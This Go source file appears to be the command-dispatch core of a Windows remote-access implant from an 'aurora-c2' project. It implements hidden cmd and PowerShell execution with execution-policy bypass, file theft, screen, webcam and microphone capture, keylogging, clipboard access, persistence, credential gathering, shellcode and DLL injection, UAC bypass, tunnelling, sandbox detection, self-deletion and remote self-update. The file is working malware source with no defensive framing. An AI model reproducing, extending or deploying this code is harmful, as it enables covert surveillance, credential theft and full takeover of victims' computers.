package agent

import (
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"encoding/csv"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"mime"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"aurora-c2/agent/internal/win"
	"aurora-c2/pkg/protocol"
)

type reply struct {
	ID     string
	Result protocol.Result
	After  func()
}

func okReply(output string, data any) *reply {
	r := &reply{Result: protocol.Result{Status: "ok", Output: output}}
	if data != nil {
		if raw, err := json.Marshal(data); err == nil {
			r.Result.Data = raw
		}
	}
	return r
}

func errReply(format string, args ...any) *reply {
	return &reply{Result: protocol.Result{Status: "error", Error: fmt.Sprintf(format, args...)}}
}

func decodeArgs[T any](raw json.RawMessage) (*T, error) {
	var out T
	if len(raw) == 0 {
		return &out, nil
	}
	if err := json.Unmarshal(raw, &out); err != nil {
		return nil, err
	}
	return &out, nil
}

func (s *session) dispatch(id string, cmd *protocol.Command) *reply {
	switch cmd.Type {
	case protocol.CmdShellExec:
		return s.handleShell(cmd.Args)
	case protocol.CmdFileList:
		return s.handleFileList(cmd.Args)
	case protocol.CmdFileDownload:
		return s.handleFileDownload(id, cmd.Args)
	case protocol.CmdFileUploadBegin:
		return s.handleUploadBegin(cmd.Args)
	case protocol.CmdFileUploadChunk:
		return s.handleUploadChunk(cmd.Args)
	case protocol.CmdFileUploadEnd:
		return s.handleUploadEnd(cmd.Args)
	case protocol.CmdProcessList:
		return s.handleProcessList()
	case protocol.CmdProcessKill:
		return s.handleProcessKill(cmd.Args)
	case protocol.CmdScreenCapture:
		return s.handleScreenCapture(id, cmd.Args)
	case protocol.CmdDisplayStart:
		return s.handleDisplayStart(cmd.Args)
	case protocol.CmdDisplayStop:
		return s.handleDisplayStop(cmd.Args)
	case protocol.CmdInputMouse:
		return s.handleInputMouse(cmd.Args)
	case protocol.CmdInputKey:
		return s.handleInputKey(cmd.Args)
	case protocol.CmdInputText:
		return s.handleInputText(cmd.Args)
	case protocol.CmdKeylogStart:
		return s.handleKeylogStart(cmd.Args)
	case protocol.CmdKeylogStop:
		return s.handleKeylogStop()
	case protocol.CmdClipboardGet:
		return s.handleClipboardGet()
	case protocol.CmdClipboardSet:
		return s.handleClipboardSet(cmd.Args)
	case protocol.CmdPersistInstall:
		return s.handlePersistInstall(cmd.Args)
	case protocol.CmdPersistRemove:
		return s.handlePersistRemove(cmd.Args)
	case protocol.CmdCredGather:
		return s.handleCredGather()
	case protocol.CmdInjectShellcode:
		return s.handleInjectShellcode(cmd.Args)
	case protocol.CmdInjectDLL:
		return s.handleInjectDLL(cmd.Args)
	case protocol.CmdUACBypass:
		return s.handleUACBypass(cmd.Args)
	case protocol.CmdTunnelOpen:
		return s.handleTunnelOpen(cmd.Args)
	case protocol.CmdTunnelData:
		return s.handleTunnelData(cmd.Args)
	case protocol.CmdTunnelClose:
		return s.handleTunnelClose(cmd.Args)
	case protocol.CmdAudioRecord:
		return s.handleAudioRecord(id, cmd.Args)
	case protocol.CmdWebcamCapture:
		return s.handleWebcamCapture(id, cmd.Args)
	case protocol.CmdEnvCheck:
		return s.handleEnvCheck()
	case protocol.CmdAgentExit:
		return s.handleAgentExit()
	case protocol.CmdAgentUninstall:
		return s.handleAgentUninstall()
	case protocol.CmdAgentUpdate:
		return s.handleAgentUpdate(cmd.Args)
	default:
		return errReply("unsupported command %q", cmd.Type)
	}
}

// resolveShellExecutable locates cmd.exe or Windows PowerShell. Some
// hardened environments omit the PowerShell directory from PATH, so the
// well-known absolute location is tried as a fallback.
func resolveShellExecutable(kind string) (string, error) {
	var candidates []string
	switch kind {
	case "cmd":
		candidates = []string{
			"cmd.exe",
			filepath.Join(os.Getenv("SystemRoot"), "System32", "cmd.exe"),
		}
	case "powershell":
		candidates = []string{
			"powershell.exe",
			filepath.Join(os.Getenv("SystemRoot"), "System32", "WindowsPowerShell", "v1.0", "powershell.exe"),
			"pwsh.exe",
		}
	default:
		return "", fmt.Errorf("unknown shell %q", kind)
	}
	for _, c := range candidates {
		if c == "" {
			continue
		}
		if p, err := exec.LookPath(c); err == nil {
			return p, nil
		}
	}
	return "", fmt.Errorf("%s executable not found", kind)
}

// ---------------------------------------------------------------- shell

// limitedBuffer retains at most limit bytes while continuing to drain all
// output from the command, so a chatty process cannot exhaust agent memory.
type limitedBuffer struct {
	mu        sync.Mutex
	buf       []byte
	limit     int
	truncated bool
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	remaining := b.limit - len(b.buf)
	if remaining > 0 {
		if len(p) <= remaining {
			b.buf = append(b.buf, p...)
		} else {
			b.buf = append(b.buf, p[:remaining]...)
			b.truncated = true
		}
	} else if len(p) > 0 {
		b.truncated = true
	}
	return len(p), nil
}

func (b *limitedBuffer) Bytes() []byte {
	b.mu.Lock()
	defer b.mu.Unlock()
	return append([]byte(nil), b.buf...)
}

func (s *session) handleShell(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.ShellExecArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if strings.TrimSpace(args.Command) == "" {
		return errReply("command is empty")
	}
	timeout := time.Duration(args.TimeoutSec) * time.Second
	if timeout <= 0 {
		timeout = 60 * time.Second
	}
	if timeout > 10*time.Minute {
		timeout = 10 * time.Minute
	}
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	// Do not leave a long-running shell behind once this session is gone.
	go func() {
		select {
		case <-s.closed:
			cancel()
		case <-ctx.Done():
		}
	}()

	var c *exec.Cmd
	switch strings.ToLower(strings.TrimSpace(args.Shell)) {
	case "", "cmd":
		exe, err := resolveShellExecutable("cmd")
		if err != nil {
			return errReply("%v", err)
		}
		c = exec.CommandContext(ctx, exe, "/C", args.Command)
	case "powershell", "ps":
		exe, err := resolveShellExecutable("powershell")
		if err != nil {
			return errReply("%v", err)
		}
		c = exec.CommandContext(ctx, exe, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", args.Command)
	default:
		return errReply("unsupported shell %q", args.Shell)
	}
	if args.Cwd != "" {
		c.Dir = args.Cwd
	}
	win.HideWindow(c)
	outBuf := &limitedBuffer{limit: 4 << 20}
	c.Stdout = outBuf
	c.Stderr = outBuf
	// CommandContext kills only the direct child. WaitDelay keeps Wait from
	// blocking forever if grandchildren still hold the stdout/stderr pipes.
	c.WaitDelay = 5 * time.Second
	runErr := c.Run()
	text := win.OEMToString(outBuf.Bytes())
	if outBuf.truncated {
		text += "\n[output truncated]"
	}
	exitCode := 0
	if runErr != nil {
		var ee *exec.ExitError
		if errors.As(runErr, &ee) {
			exitCode = ee.ExitCode()
		} else {
			exitCode = -1
			text += "\n" + runErr.Error()
		}
	}
	if errors.Is(ctx.Err(), context.DeadlineExceeded) {
		text += "\n[command timed out]"
		if exitCode == 0 {
			exitCode = -1
		}
	} else if errors.Is(ctx.Err(), context.Canceled) {
		text += "\n[command canceled]"
		if exitCode == 0 {
			exitCode = -1
		}
	}
	return okReply(text, protocol.ShellExecData{ExitCode: exitCode})
}

// ---------------------------------------------------------------- files

func (s *session) handleFileList(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.FileListArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	p := strings.TrimSpace(args.Path)
	if p == "" {
		p = `C:\`
	}
	clean := filepath.Clean(p)
	entries, err := os.ReadDir(clean)
	if err != nil {
		return errReply("list %s: %v", clean, err)
	}
	out := make([]protocol.FileEntry, 0, len(entries))
	for _, e := range entries {
		info, ierr := e.Info()
		if ierr != nil {
			continue
		}
		out = append(out, protocol.FileEntry{
			Name:    e.Name(),
			Path:    filepath.Join(clean, e.Name()),
			IsDir:   e.IsDir(),
			Size:    info.Size(),
			ModTime: info.ModTime().UnixMilli(),
			Mode:    info.Mode().String(),
		})
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].IsDir != out[j].IsDir {
			return out[i].IsDir
		}
		return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name)
	})
	return okReply("", protocol.FileListData{Path: clean, Entries: out})
}

func (s *session) handleFileDownload(id string, raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.FileDownloadArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	p := strings.TrimSpace(args.Path)
	if p == "" {
		return errReply("path is required")
	}
	f, err := os.Open(p)
	if err != nil {
		return errReply("open %s: %v", p, err)
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return errReply("stat %s: %v", p, err)
	}
	if st.IsDir() {
		return errReply("%s is a directory", p)
	}
	name := filepath.Base(p)
	mimeType := mime.TypeByExtension(filepath.Ext(name))
	if mimeType == "" {
		mimeType = "application/octet-stream"
	}
	if err := s.sendArtifactReader(id, name, "file", mimeType, f, st.Size()); err != nil {
		return errReply("send artifact: %v", err)
	}
	return okReply("", map[string]any{"artifactId": id, "name": name, "size": st.Size()})
}

// ---------------------------------------------------------------- processes

func parseMemKB(raw string) int64 {
	v := strings.TrimSpace(raw)
	v = strings.TrimSuffix(v, "K")
	v = strings.TrimSuffix(v, "k")
	v = strings.ReplaceAll(v, ",", "")
	v = strings.TrimSpace(v)
	n, _ := strconv.ParseInt(v, 10, 64)
	return n
}

func (s *session) handleProcessList() *reply {
	var procs []protocol.ProcessInfo
	// Prefer tasklist for session/memory detail, but fall back to the
	// Toolhelp snapshot API when tasklist is blocked or unavailable.
	if _, out, err := win.RunHidden("tasklist", "/FO", "CSV", "/NH"); err == nil && strings.TrimSpace(out) != "" {
		r := csv.NewReader(strings.NewReader(out))
		r.FieldsPerRecord = -1
		r.LazyQuotes = true
		if records, perr := r.ReadAll(); perr == nil {
			for _, rec := range records {
				if len(rec) < 5 {
					continue
				}
				pid, aerr := strconv.Atoi(strings.TrimSpace(rec[1]))
				if aerr != nil {
					continue
				}
				procs = append(procs, protocol.ProcessInfo{
					PID:     pid,
					Name:    strings.TrimSpace(rec[0]),
					Session: strings.TrimSpace(rec[2]),
					MemKB:   parseMemKB(rec[4]),
				})
			}
		}
	}
	if len(procs) == 0 {
		list, err := win.ListProcesses()
		if err != nil {
			return errReply("process enumeration failed: %v", err)
		}
		for _, p := range list {
			procs = append(procs, protocol.ProcessInfo{PID: p.PID, Name: p.Name})
		}
	}
	if len(procs) == 0 {
		return errReply("process enumeration returned no entries")
	}
	return okReply("", protocol.ProcessListData{Processes: procs})
}

func (s *session) handleProcessKill(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.ProcessKillArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if args.PID <= 0 {
		return errReply("invalid pid")
	}
	if args.PID == os.Getpid() {
		return errReply("refusing to kill the agent process")
	}
	p, err := os.FindProcess(args.PID)
	if err != nil {
		return errReply("find process: %v", err)
	}
	if err := p.Kill(); err != nil {
		return errReply("kill process: %v", err)
	}
	return okReply("terminated", nil)
}

// ---------------------------------------------------------------- artifacts

func (s *session) sendArtifactReader(transferID, name, kind, mimeType string, r io.Reader, size int64) error {
	h := sha256.New()
	buf := make([]byte, protocol.UploadChunkSize)
	seq := 0
	var total int64
	for {
		n, err := r.Read(buf)
		if n > 0 {
			chunk := make([]byte, n)
			copy(chunk, buf[:n])
			_, _ = h.Write(chunk)
			total += int64(n)
			s.emit(protocol.EvTransferChunk, protocol.TransferChunk{TransferID: transferID, Seq: seq, Data: chunk})
			seq++
		}
		if err == io.EOF {
			break
		}
		if err != nil {
			s.emit(protocol.EvTransferComplete, protocol.TransferComplete{
				TransferID: transferID, Name: name, Kind: kind, Mime: mimeType, Size: total, Err: err.Error(),
			})
			return err
		}
	}
	s.emit(protocol.EvTransferComplete, protocol.TransferComplete{
		TransferID: transferID,
		Name:       name,
		Kind:       kind,
		Mime:       mimeType,
		SHA256:     hex.EncodeToString(h.Sum(nil)),
		Size:       total,
	})
	return nil
}

func (s *session) sendArtifactBytes(transferID, name, kind, mimeType string, data []byte) error {
	return s.sendArtifactReader(transferID, name, kind, mimeType, bytes.NewReader(data), int64(len(data)))
}

func (s *session) handleScreenCapture(id string, raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.ScreenCaptureArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	data, w, h, err := win.CaptureScreenJPEG(args.Quality)
	if err != nil {
		return errReply("screen capture failed: %v", err)
	}
	name := fmt.Sprintf("screen-%d.jpg", time.Now().UnixMilli())
	if err := s.sendArtifactBytes(id, name, "image", "image/jpeg", data); err != nil {
		return errReply("send screenshot: %v", err)
	}
	return okReply("", map[string]any{"artifactId": id, "width": w, "height": h, "name": name})
}

// ---------------------------------------------------------------- clipboard

func (s *session) handleClipboardGet() *reply {
	text, err := win.GetClipboardText()
	if err != nil {
		return errReply("clipboard: %v", err)
	}
	return okReply("", protocol.ClipboardData{Text: text})
}

func (s *session) handleClipboardSet(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.ClipboardSetArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if err := win.SetClipboardText(args.Text); err != nil {
		return errReply("clipboard: %v", err)
	}
	return okReply("clipboard updated", nil)
}

// ---------------------------------------------------------------- persistence

func (s *session) handlePersistInstall(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.PersistArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	name := args.Name
	if name == "" {
		name = win.PersistName(s.agent.name)
	}
	if err := win.InstallPersistence(args.Method, name, ""); err != nil {
		return errReply("persistence install: %v", err)
	}
	return okReply("persistence installed via "+args.Method, nil)
}

func (s *session) handlePersistRemove(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.PersistArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	name := args.Name
	if name == "" {
		name = win.PersistName(s.agent.name)
	}
	if err := win.RemovePersistence(args.Method, name); err != nil {
		return errReply("persistence remove: %v", err)
	}
	return okReply("persistence removed via "+args.Method, nil)
}

// ---------------------------------------------------------------- credentials

func (s *session) handleCredGather() *reply {
	data := win.GatherCredentials()
	return okReply(fmt.Sprintf("collected %d credential entries", len(data.Credentials)), data)
}

// ---------------------------------------------------------------- injection

func (s *session) handleInjectShellcode(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.InjectShellcodeArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if len(args.Data) == 0 {
		return errReply("shellcode data is empty")
	}
	if err := win.InjectShellcode(args.PID, args.Data); err != nil {
		return errReply("shellcode injection: %v", err)
	}
	return okReply("shellcode executed", nil)
}

func (s *session) handleInjectDLL(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.InjectDLLArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if err := win.InjectDLL(args.PID, args.Path); err != nil {
		return errReply("dll injection: %v", err)
	}
	return okReply("dll injected", nil)
}

func (s *session) handleUACBypass(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.UACBypassArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if err := win.UACBypass(args.Method, args.Command); err != nil {
		return errReply("uac bypass: %v", err)
	}
	return okReply("elevated command launched", nil)
}

// ---------------------------------------------------------------- audio/video

func (s *session) handleAudioRecord(id string, raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.AudioRecordArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	path, err := win.RecordAudio(args.DurationSec)
	if err != nil {
		return errReply("audio record: %v", err)
	}
	defer os.Remove(path)
	data, err := os.ReadFile(path)
	if err != nil {
		return errReply("read recording: %v", err)
	}
	name := fmt.Sprintf("audio-%d.wav", time.Now().UnixMilli())
	if err := s.sendArtifactBytes(id, name, "audio", "audio/wav", data); err != nil {
		return errReply("send recording: %v", err)
	}
	return okReply("", map[string]any{"artifactId": id, "name": name, "size": len(data)})
}

func (s *session) handleWebcamCapture(id string, raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.WebcamCaptureArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	path, err := win.CaptureWebcam(args.Device, args.Quality)
	if err != nil {
		return errReply("webcam capture: %v", err)
	}
	defer os.Remove(path)
	data, err := os.ReadFile(path)
	if err != nil {
		return errReply("read capture: %v", err)
	}
	name := fmt.Sprintf("webcam-%d.jpg", time.Now().UnixMilli())
	if err := s.sendArtifactBytes(id, name, "image", "image/jpeg", data); err != nil {
		return errReply("send capture: %v", err)
	}
	return okReply("", map[string]any{"artifactId": id, "name": name, "size": len(data)})
}

// ---------------------------------------------------------------- environment

func (s *session) handleEnvCheck() *reply {
	e := win.CheckEnvironment()
	return okReply("", protocol.EnvCheckData{
		Suspicious:   e.Suspicious,
		Reasons:      e.Reasons,
		Manufacturer: e.Manufacturer,
		Model:        e.Model,
	})
}

// ---------------------------------------------------------------- lifecycle

func (s *session) handleAgentExit() *reply {
	r := okReply("agent exiting", nil)
	r.After = func() {
		time.Sleep(300 * time.Millisecond)
		os.Exit(0)
	}
	return r
}

func (s *session) handleAgentUninstall() *reply {
	name := win.PersistName(s.agent.name)
	for _, method := range []string{"run", "startup", "schtask", "watchdog"} {
		_ = win.RemovePersistence(method, name)
	}
	r := okReply("agent uninstalling", nil)
	r.After = func() {
		win.SelfDelete()
		time.Sleep(500 * time.Millisecond)
		os.Exit(0)
	}
	return r
}

func (s *session) handleAgentUpdate(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.UpdateArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if args.URL == "" || args.SHA256 == "" {
		return errReply("url and sha256 are required")
	}
	client := &http.Client{
		Timeout: 90 * time.Second,
		Transport: &http.Transport{TLSClientConfig: &tls.Config{
			InsecureSkipVerify: s.agent.cfg.InsecureTLS, //nolint:gosec
		}},
	}
	resp, err := client.Get(args.URL)
	if err != nil {
		return errReply("download update: %v", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return errReply("download update: http %d", resp.StatusCode)
	}
	data, err := io.ReadAll(io.LimitReader(resp.Body, 100<<20+1))
	if err != nil {
		return errReply("download update: %v", err)
	}
	if len(data) > 100<<20 {
		return errReply("update exceeds 100 MiB limit")
	}
	sum := sha256.Sum256(data)
	if !strings.EqualFold(hex.EncodeToString(sum[:]), strings.TrimSpace(args.SHA256)) {
		return errReply("update checksum mismatch")
	}
	tmp, err := os.CreateTemp("", "aurora-update-*.exe")
	if err != nil {
		return errReply("stage update: %v", err)
	}
	if _, err := tmp.Write(data); err != nil {
		_ = tmp.Close()
		_ = os.Remove(tmp.Name())
		return errReply("stage update: %v", err)
	}
	_ = tmp.Close()
	if err := win.ScheduleReplace(tmp.Name()); err != nil {
		_ = os.Remove(tmp.Name())
		return errReply("schedule update: %v", err)
	}
	r := okReply("update scheduled", nil)
	r.After = func() {
		time.Sleep(1200 * time.Millisecond)
		os.Exit(0)
	}
	return r
}
